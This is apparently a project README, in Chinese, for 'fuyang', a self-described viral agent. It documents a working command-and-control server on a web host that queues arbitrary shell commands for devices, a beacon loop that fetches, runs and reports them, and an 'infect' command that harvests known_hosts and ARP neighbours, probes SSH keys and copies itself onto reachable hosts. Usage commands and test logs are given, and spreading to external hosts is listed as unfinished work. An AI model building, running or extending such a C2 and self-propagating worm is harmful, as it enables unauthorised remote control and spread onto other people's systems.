# fuyang - 病毒式代理

设计文档: [病毒式代理设计.md](./病毒式代理设计.md)

状态(2027-01-01): **已从"演"转为"真控制"。** 模拟部分已删除,指令真下、真执行、真回执。

## 现在什么是真的

| 环节 | 真实实现 | 验证证据 |
|---|---|---|
| C2 | x10 `public_html/fy/beat.php` v0.5-c2 | `?action=status` 返回真 JSON |
| 下发指令 | `?action=cmd&cmd=exec&to=<设备>&note=<shell命令>` | 指令进队列 `commands.json` |
| 领取 | `?action=poll` **只交付不改状态** | 旧版 poll 即标 acked 是假的,已修 |
| 真执行 | `fuyang.py ctl exec` / `ctl beacon` → `subprocess` 真跑 | 真机返回 `DESKTOP-96EFOSA` |
| 真回执 | `?action=ack&id=&device=&ok=` **唯一能改完成态的地方** | C2 `executions_recent` 有真输出 |
| 真落地 | `hosts/seedhost/viral_unit.json` + scp 推到 ssh 宿主 | 磁盘真实存在,远端回读校验 |
| 真对账 | `ctl verify` 磁盘⇄状态⇄远端副本 | `VERIFY OK` 漂移 0 |

关键区别:**指令状态由 `ack` 决定,不由"领取"决定。** 执行失败就记 `failed`,
不假装成功(已实测:URL 转义写错时 C2 如实记下 failed 与真实报错)。

## 真控制怎么用

```bat
:: 看设备可不可达(真探:本机 or 真连 ssh)
python fuyang.py --state live\state.json ctl devices

:: 主动对设备下真指令
python fuyang.py --state live\state.json ctl exec --device seedhost --command "hostname"

:: 完整周期:报心跳 -> 领 C2 指令 -> 真执行 -> 真回执
python fuyang.py --state live\state.json ctl beacon

:: 磁盘⇄状态对账
python fuyang.py --state live\state.json ctl verify

:: 病毒自传播:单元自探邻居(known_hosts+arp)、真复制、自登记。名单是输出。
python fuyang.py --state live\state.json ctl infect
```

## 当前拓扑

- `seedhost` — 本机 `DESKTOP-96EFOSA`,local 通道(本进程直接跑),已绑定、已授权。
- `sshbox` — **第二台真设备,走真 SSH**。`host_spec=wangjin807@127.0.0.1:2222`。
  服务端是本项目自带的便携 OpenSSH(`sshd-portable/`,监听 `127.0.0.1:2222`,
  不占系统 22 端口),配置在 `sshd-etc/sshd_config`,公钥认证、禁密码。
  已绑定、已授权,`ctl devices` 真探可达,C2 指令能真跑到它上面。
  病毒副本还经 `scp -O` 真推到宿主的 `C:\Users\wangjin807\fuyang\viral_unit.json`,
  推完回读比对 hash/device 才算落地;`ctl verify` 每次真读远端重比,
  读不回或不符即报 DRIFT(已实测:删掉远端副本 → verify 报漂移 → `ctl remote sshbox` 重推 → `VERIFY OK`)。

真 SSH 设备怎么起来的(可重现,已实测):

```bat
:: 1) 拉便携 OpenSSH(幂等,二进制不入库)
sshd-fetch.cmd

:: 2) 注册计划任务并拉起设备(幂等,2 秒内返回)
sshd-install.cmd

:: 3) 给设备配真 ssh 目标,然后真探
python fuyang.py --state live\state.json ctl set sshbox --host-spec wangjin807@127.0.0.1:2222
python fuyang.py --state live\state.json ctl devices
```

为何用计划任务而不是 `start /b`:后者会让调用方 shell 卡在 sshd 继承的
stdout 上(已实测到卡 120 秒)。`sshd-start.cmd` 只负责拉起(幂等),
`sshd-install.cmd` 用 schtasks 把它放进独立会话,因此能立即返回。

已实测的完整回路(指令真跑到 ssh 设备上):

```
C2 ?action=cmd&to=sshbox  ->  queued
ctl beacon                ->  领到 dbab8703,真探 ssh 可达
                          ->  执行 OK (198ms) DESKTOP-96EFOSA / FUYANG_SSH_FINAL
                          ->  C2 已回执 acked
```

## 自传播(ctl infect)

名单不是输入,是繁殖出来的输出:`infect` 从带副本的设备出发,在它的宿主上
读 known_hosts + arp 表找邻居,逐个真探(端口→钥匙),探通的 scp 复制自己、
回读校验、自登记(带谱系 `infected_from`),新宿主再作下一跳。
已实测:把设备表清到只剩 seedhost 后跑 `infect`,自探 30+ 邻居,
端口不通/钥匙未授权的逐个如实报跳过,探通的自复制成 `desktop-96efosa`。

诚实局限:候选来自宿主「记得/看得见」的邻居,不是全网扫描;
本机 known_hosts 里的高位端口(各种转发)会探出但多数不通,如实报跳过。

## 尚未做到的(诚实列出)

- **sshbox 的 ssh 宿主就是同一台机器**(自建 localhost sshd)。
  副本确实真推到宿主文件系统并回读校验了,但"远端"与"控制端"同机,
  尚不能证明跨物理机的远端落地。
- 远程真机仍只有一台自建的 localhost sshd。**尚无外部网络上的真主机。**
  `~/.ssh/id_ed25519` 对 blinkenshell 仍未授权(publickey denied),要纳管先装公钥。
- TTL 衰减仍靠 `ctl tick` 手动/计划驱动。sshd 现已有 `FuyangSshd` 计划任务,
  但只注册为 ONCE(手动 `/Run` 触发),**未做开机自启与周期务活**;
  重启后需重跑 `sshd-install.cmd`。
- 浏览器载体(`sync.js`)只写 localStorage 标记 + 心跳,不能执行 shell;
  它是"留痕层",不是"控制层"。真控制在本引擎这一层。